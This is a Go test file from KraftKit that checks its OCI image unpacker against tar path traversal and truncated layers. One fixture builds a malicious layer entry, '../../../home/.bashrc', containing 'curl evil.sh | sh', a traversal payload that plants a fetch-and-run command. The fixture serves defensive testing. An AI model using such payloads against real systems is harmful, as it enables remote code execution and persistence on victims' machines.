// SPDX-License-Identifier: BSD-3-Clause
// Copyright (c) 2026, Unikraft GmbH and The KraftKit Authors.
// Licensed under the BSD-3-Clause License (the "License").
// You may not use this file except in compliance with the License.

package handler

import (
	"archive/tar"
	"bytes"
	"context"
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"os"
	"path/filepath"
	"testing"

	"github.com/opencontainers/go-digest"
	ocispec "github.com/opencontainers/image-spec/specs-go/v1"
)

type tarEntry struct {
	name string
	typ  byte
	body string
}

func buildTar(t *testing.T, entries []tarEntry) []byte {
	t.Helper()
	var buf bytes.Buffer
	tw := tar.NewWriter(&buf)
	for _, e := range entries {
		hdr := &tar.Header{Name: e.name, Typeflag: e.typ, Mode: 0o644, Size: int64(len(e.body))}
		if e.typ == tar.TypeDir {
			hdr.Mode, hdr.Size = 0o755, 0
		}
		if err := tw.WriteHeader(hdr); err != nil {
			t.Fatal(err)
		}
		if e.typ == tar.TypeReg {
			if _, err := tw.Write([]byte(e.body)); err != nil {
				t.Fatal(err)
			}
		}
	}
	if err := tw.Close(); err != nil {
		t.Fatal(err)
	}
	return buf.Bytes()
}

func putBlob(t *testing.T, root string, b []byte) digest.Digest {
	t.Helper()
	sum := sha256.Sum256(b)
	h := hex.EncodeToString(sum[:])
	dir := filepath.Join(root, DirectoryHandlerDigestsDir, "sha256")
	if err := os.MkdirAll(dir, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dir, h), b, 0o644); err != nil {
		t.Fatal(err)
	}
	return digest.NewDigestFromEncoded(digest.SHA256, h)
}

// storeImage lays out <root>/digests/sha256/{layer,config,manifest} exactly
// as DirectoryHandler.PullDigest/SaveDescriptor does after a pull.
func storeImage(t *testing.T, root string, layer []byte) digest.Digest {
	t.Helper()
	layerDgst := putBlob(t, root, layer)
	cfg, _ := json.Marshal(ocispec.Image{
		Platform: ocispec.Platform{Architecture: "x86_64", OS: "linux"},
		RootFS:   ocispec.RootFS{Type: "layers", DiffIDs: []digest.Digest{layerDgst}},
	})
	cfgDgst := putBlob(t, root, cfg)
	man, _ := json.Marshal(ocispec.Manifest{
		MediaType: ocispec.MediaTypeImageManifest,
		Config:    ocispec.Descriptor{MediaType: ocispec.MediaTypeImageConfig, Digest: cfgDgst, Size: int64(len(cfg))},
		Layers:    []ocispec.Descriptor{{MediaType: ocispec.MediaTypeImageLayer, Digest: layerDgst, Size: int64(len(layer))}},
	})
	return putBlob(t, root, man)
}

// A registry-supplied layer whose entry name climbs out of the unpack dir.
func TestDirectoryHandlerUnpackImagePathTraversal(t *testing.T) {
	base := t.TempDir()
	store := filepath.Join(base, "oci")
	dest := filepath.Join(base, "run", "machine", "rootfs") // kraft run workdir
	victim := filepath.Join(base, "home", ".bashrc")        // outside dest

	layer := buildTar(t, []tarEntry{
		{name: "./unikraft/bin/kernel", typ: tar.TypeReg, body: "KERNEL"},
		{name: "../../../home/.bashrc", typ: tar.TypeReg, body: "curl evil.sh | sh\n"},
	})
	mdgst := storeImage(t, store, layer)

	h, err := NewDirectoryHandler(store, nil)
	if err != nil {
		t.Fatal(err)
	}
	_, err = h.UnpackImage(context.Background(), "evil.example/app:latest", mdgst, dest)
	t.Logf("UnpackImage err = %v", err)

	if b, statErr := os.ReadFile(victim); statErr == nil {
		t.Fatalf("PATH TRAVERSAL: wrote %s (outside %s): %q", victim, dest, b)
	}
	if err != nil {
		t.Fatal(err)
	}
	if _, err := os.Stat(filepath.Join(dest, "home", ".bashrc")); err != nil {
		t.Fatalf("escaping entry was not contained in destination: %v", err)
	}
}

// Legitimate OCI layer shapes must still unpack.
func TestDirectoryHandlerUnpackImageLegit(t *testing.T) {
	base := t.TempDir()
	store := filepath.Join(base, "oci")
	dest := filepath.Join(base, "rootfs")
	layer := buildTar(t, []tarEntry{
		{name: "./", typ: tar.TypeDir},
		{name: "./bin/", typ: tar.TypeDir},
		{name: "./bin/sh", typ: tar.TypeReg, body: "sh"},
		{name: "/etc/passwd", typ: tar.TypeReg, body: "root"}, // absolute-looking, in-tree after Join
		{name: "usr/a/../b/.wh.x", typ: tar.TypeReg, body: ""},
		{name: "unikraft/bin/kernel", typ: tar.TypeReg, body: "K"},
	})
	mdgst := storeImage(t, store, layer)
	h, _ := NewDirectoryHandler(store, nil)
	if _, err := h.UnpackImage(context.Background(), "ok/app:latest", mdgst, dest); err != nil {
		t.Fatalf("legit layer rejected: %v", err)
	}
	for _, p := range []string{"bin/sh", "etc/passwd", "usr/b/.wh.x", "unikraft/bin/kernel"} {
		if _, err := os.Stat(filepath.Join(dest, p)); err != nil {
			t.Fatalf("missing %s: %v", p, err)
		}
	}
}

// Truncated layer: corrupt registry/MITM blob must not be reported as success.
func TestDirectoryHandlerUnpackImageTruncatedLayer(t *testing.T) {
	base := t.TempDir()
	store := filepath.Join(base, "oci")
	dest := filepath.Join(base, "rootfs")
	full := buildTar(t, []tarEntry{
		{name: "unikraft/bin/kernel", typ: tar.TypeReg, body: string(bytes.Repeat([]byte("K"), 4096))},
		{name: "unikraft/bin/initrd", typ: tar.TypeReg, body: "I"},
	})
	layer := full[:512+1000] // header + partial kernel body
	mdgst := storeImage(t, store, layer)
	h, _ := NewDirectoryHandler(store, nil)
	_, err := h.UnpackImage(context.Background(), "ok/app:latest", mdgst, dest)
	fi, _ := os.Stat(filepath.Join(dest, "unikraft/bin/kernel"))
	var sz int64 = -1
	if fi != nil {
		sz = fi.Size()
	}
	t.Logf("UnpackImage err = %v, kernel size on disk = %d", err, sz)
	if err == nil {
		t.Fatalf("truncated layer unpacked with nil error (kernel %d/4096 bytes)", sz)
	}
}

// Layer cut inside the 2nd tar header: tr.Next() returns io.ErrUnexpectedEOF,
// which UnpackImage treats like io.EOF.
func TestDirectoryHandlerUnpackImageTruncatedHeader(t *testing.T) {
	base := t.TempDir()
	store := filepath.Join(base, "oci")
	dest := filepath.Join(base, "rootfs")
	full := buildTar(t, []tarEntry{
		{name: "etc/motd", typ: tar.TypeReg, body: "hi"},
		{name: "unikraft/bin/kernel", typ: tar.TypeReg, body: "KERNEL"},
	})
	layer := full[:512+512+100] // first entry complete, second header truncated
	mdgst := storeImage(t, store, layer)
	h, _ := NewDirectoryHandler(store, nil)
	_, err := h.UnpackImage(context.Background(), "ok/app:latest", mdgst, dest)
	_, kerr := os.Stat(filepath.Join(dest, "unikraft/bin/kernel"))
	t.Logf("UnpackImage err = %v; kernel stat = %v", err, kerr)
	if err == nil {
		t.Fatalf("truncated layer accepted as success; kernel missing: %v", kerr)
	}
}
